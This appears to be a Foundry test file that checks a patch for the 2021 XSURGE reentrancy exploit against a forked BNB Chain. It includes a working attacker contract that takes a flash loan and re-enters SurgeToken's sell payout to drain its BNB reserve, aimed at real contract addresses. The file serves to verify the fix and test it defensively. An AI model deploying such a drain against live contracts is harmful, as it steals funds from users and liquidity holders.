// SPDX-License-Identifier: UNLICENSED
pragma solidity >=0.7.0 <0.9.0;

import "forge-std/Test.sol";

// Patch verification for the XSURGE / Surge (Aug 2021) reentrancy.
//
// The fix (patch/fix.diff): SurgeToken.sell() burns the sold SURGE (seller balance and
// _totalSupply) BEFORE it sends the BNB payout, instead of after it
// (checks-effects-interactions). The patched runtime in patch/runtime/<address>.hex is the
// patched source (patch/src/SurgeToken.sol) compiled with the on-chain contract's exact
// compiler settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is
// the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2021-08-XSURGE_exp --match-path test/XSURGE_patch.sol -vv

interface IWBNBp {
    function deposit() external payable;
    function withdraw(uint256 wad) external;
    function transfer(address dst, uint256 wad) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
}

interface ISurgeP {
    function sell(uint256 tokenAmount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function calculatePrice() external view returns (uint256);
}

interface IPancakePairP {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

address constant PANCAKE_PAIR = 0x0eD7e52944161450477ee417DE9Cd3a859b14fD0;
address constant SURGE_ADDR = 0xE1E1Aa58983F6b8eE8E4eCD206ceA6578F036c21;
IWBNBp constant WBNB_P = IWBNBp(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
ISurgeP constant SURGE_P = ISurgeP(SURGE_ADDR);

/// The DeFiHackLabs attack from test/XSURGE_exp.sol (testExploit + pancakeCall + receive),
/// moved into its own contract so it can run against both versions. Same storage as the
/// Playground's exploit (`mywallet` and `time` packed in one slot), so the re-entrant buys
/// in the 40,000-gas payout callback cost the same gas as there.
contract XSurgeAttacker {
    address public mywallet;
    uint8 public time = 0;

    constructor(address _mywallet) {
        mywallet = _mywallet;
    }

    function run() external {
        IPancakePairP(PANCAKE_PAIR).swap(0, 10_000 * 1e18, address(this), "0x00");
    }

    function pancakeCall(address, uint256, uint256, bytes calldata) external {
        WBNB_P.withdraw(WBNB_P.balanceOf(address(this)));
        _spiral();
        WBNB_P.deposit{value: address(this).balance}();
        WBNB_P.transfer(PANCAKE_PAIR, 10_030 * 1e18);
        WBNB_P.transfer(mywallet, WBNB_P.balanceOf(address(this)));
    }

    /// Buy with all BNB, then the 7 sells (6 of which re-buy inside the payout callback).
    function _spiral() internal {
        (bool buy_successful,) = payable(SURGE_ADDR).call{value: address(this).balance, gas: 40_000}("");
        buy_successful;
        SURGE_P.sell(SURGE_P.balanceOf(address(this)));
        SURGE_P.sell(SURGE_P.balanceOf(address(this)));
        SURGE_P.sell(SURGE_P.balanceOf(address(this)));
        SURGE_P.sell(SURGE_P.balanceOf(address(this)));
        SURGE_P.sell(SURGE_P.balanceOf(address(this)));
        SURGE_P.sell(SURGE_P.balanceOf(address(this)));
        SURGE_P.sell(SURGE_P.balanceOf(address(this)));
    }

    /// Diagnostic entry: the same buy/sell spiral funded with plain BNB instead of the flash
    /// loan, so what the spiral returns can be measured when the loan could not be repaid.
    function spiralOnly() external payable {
        _spiral();
    }

    receive() external payable {
        if (msg.sender == SURGE_ADDR && time < 6) {
            (bool buy_successful,) = payable(SURGE_ADDR).call{value: address(this).balance, gas: 40_000}("");
            buy_successful;
            time++;
        }
    }
}

contract XSurgePatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xe1e1aa58983f6b8ee8e4ecd206cea6578f036c21.hex";
    address constant ATTACKER_EOA = 0x1804c8AB1F12E6bbf3894d4083f33e07309d1f38;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 10_087_723);
        vm.label(SURGE_ADDR, "SurgeToken");
        vm.label(PANCAKE_PAIR, "CAKE/WBNB pair");
        vm.label(address(WBNB_P), "WBNB");
    }

    function _applyPatch() internal {
        vm.etch(SURGE_ADDR, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _deployAttacker() internal returns (XSurgeAttacker) {
        return new XSurgeAttacker(ATTACKER_EOA);
    }

    /// Control: on the original code the spiral drains SurgeToken's BNB reserve.
    function test_vulnerable_exploitDrainsReserve() public {
        uint256 reserveBefore = SURGE_ADDR.balance;
        XSurgeAttacker attacker = _deployAttacker();
        attacker.run();
        uint256 profit = WBNB_P.balanceOf(ATTACKER_EOA);
        emit log_named_decimal_uint("vulnerable: SurgeToken BNB before", reserveBefore, 18);
        emit log_named_decimal_uint("vulnerable: SurgeToken BNB after", SURGE_ADDR.balance, 18);
        emit log_named_decimal_uint("vulnerable: attacker WBNB profit", profit, 18);
        assertEq(profit, 12_139_323_674_904_800_361_884, "vulnerable run books the historical profit");
        assertGt(reserveBefore - SURGE_ADDR.balance, 12_000 ether, "reserve drained");
    }

    /// Patched: the same flash-loan attack reverts (the spiral cannot repay the loan) and the
    /// reserve, supply and attacker balance are unchanged.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 reserveBefore = SURGE_ADDR.balance;
        uint256 supplyBefore = SURGE_P.totalSupply();
        XSurgeAttacker attacker = _deployAttacker();

        vm.expectRevert(bytes(""));
        attacker.run();

        emit log_named_decimal_uint("patched: SurgeToken BNB before", reserveBefore, 18);
        emit log_named_decimal_uint("patched: SurgeToken BNB after", SURGE_ADDR.balance, 18);
        assertEq(SURGE_ADDR.balance, reserveBefore, "reserve untouched");
        assertEq(SURGE_P.totalSupply(), supplyBefore, "supply untouched");
        assertEq(WBNB_P.balanceOf(ATTACKER_EOA), 0, "attacker gets nothing");
    }

    /// Patched, diagnostic: the same spiral funded with 10,000 BNB of its own (no loan). Every
    /// sell and re-entrant buy goes through, but each buy is priced on the post-sale supply,
    /// so the spiral hands its BNB to SurgeToken in fees instead of draining it.
    function test_patched_spiralLosesBnb() public {
        _applyPatch();
        uint256 reserveBefore = SURGE_ADDR.balance;
        XSurgeAttacker attacker = _deployAttacker();
        vm.deal(address(this), 10_000 ether);
        attacker.spiralOnly{value: 10_000 ether}();
        uint256 out = address(attacker).balance;
        emit log_named_uint("patched spiral: re-entrant buys", attacker.time());
        emit log_named_decimal_uint("patched spiral: BNB in", 10_000 ether, 18);
        emit log_named_decimal_uint("patched spiral: BNB out", out, 18);
        emit log_named_decimal_uint("patched spiral: SurgeToken BNB gained", SURGE_ADDR.balance - reserveBefore, 18);
        assertEq(attacker.time(), 6, "all six re-entrant buys ran");
        assertLt(out, 10_000 ether, "spiral must not profit");
        assertLt(out, 10_030 ether, "could not repay the 10,030 WBNB flash loan");
        assertGt(SURGE_ADDR.balance, reserveBefore, "reserve grows instead of draining");
    }

    /// Control for the diagnostic: on the original code the same self-funded spiral drains it.
    function test_vulnerable_spiralDrainsReserve() public {
        uint256 reserveBefore = SURGE_ADDR.balance;
        XSurgeAttacker attacker = _deployAttacker();
        vm.deal(address(this), 10_000 ether);
        attacker.spiralOnly{value: 10_000 ether}();
        uint256 out = address(attacker).balance;
        emit log_named_decimal_uint("vulnerable spiral: BNB out", out, 18);
        emit log_named_decimal_uint("vulnerable spiral: SurgeToken BNB lost", reserveBefore - SURGE_ADDR.balance, 18);
        assertGt(out, 10_030 ether, "spiral repays the loan with profit");
    }

    /// The patch keeps the token working: an honest buy mints SURGE and a sell pays BNB at the
    /// quoted price and burns exactly the sold amount.
    function test_patched_buyAndSellStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        vm.deal(alice, 10 ether);

        uint256 supply0 = SURGE_P.totalSupply();
        vm.prank(alice);
        (bool ok,) = SURGE_ADDR.call{value: 10 ether}("");
        assertTrue(ok, "buy");
        uint256 bought = SURGE_P.balanceOf(alice);
        assertGt(bought, 0, "minted SURGE");
        assertEq(SURGE_P.totalSupply(), supply0 + bought, "mint adds to supply");

        uint256 sellAmount = bought / 2;
        uint256 expectedBnb = (sellAmount * 94 / 100) * SURGE_P.calculatePrice();
        uint256 aliceBnb = alice.balance;
        uint256 supply1 = SURGE_P.totalSupply();
        vm.prank(alice);
        assertTrue(SURGE_P.sell(sellAmount));
        assertEq(alice.balance - aliceBnb, expectedBnb, "paid the quoted BNB");
        assertEq(SURGE_P.balanceOf(alice), bought - sellAmount, "balance reduced");
        assertEq(SURGE_P.totalSupply(), supply1 - sellAmount, "sold SURGE burned");
        emit log_named_uint("patched: alice SURGE bought", bought);
        emit log_named_decimal_uint("patched: alice BNB from selling half", expectedBnb, 18);

        // selling more than you hold still reverts with the original check
        vm.prank(alice);
        vm.expectRevert(bytes("cannot sell above token amount"));
        SURGE_P.sell(bought);
    }

    /// A seller whose receive() rejects the payout: the sale reverts and nothing is burned.
    function test_patched_failedPayoutRevertsSale() public {
        _applyPatch();
        RejectingSeller seller = new RejectingSeller();
        vm.deal(address(seller), 1 ether);
        seller.buy();
        uint256 held = SURGE_P.balanceOf(address(seller));
        uint256 supply = SURGE_P.totalSupply();
        seller.setReject(true);
        vm.expectRevert(bytes(""));
        seller.sellAll();
        assertEq(SURGE_P.balanceOf(address(seller)), held, "balance restored");
        assertEq(SURGE_P.totalSupply(), supply, "supply restored");
    }
}

contract RejectingSeller {
    bool reject;

    function setReject(bool r) external {
        reject = r;
    }

    function buy() external {
        (bool ok,) = SURGE_ADDR.call{value: address(this).balance}("");
        require(ok, "buy failed");
    }

    function sellAll() external {
        SURGE_P.sell(SURGE_P.balanceOf(address(this)));
    }

    receive() external payable {
        require(!reject, "no BNB please");
    }
}
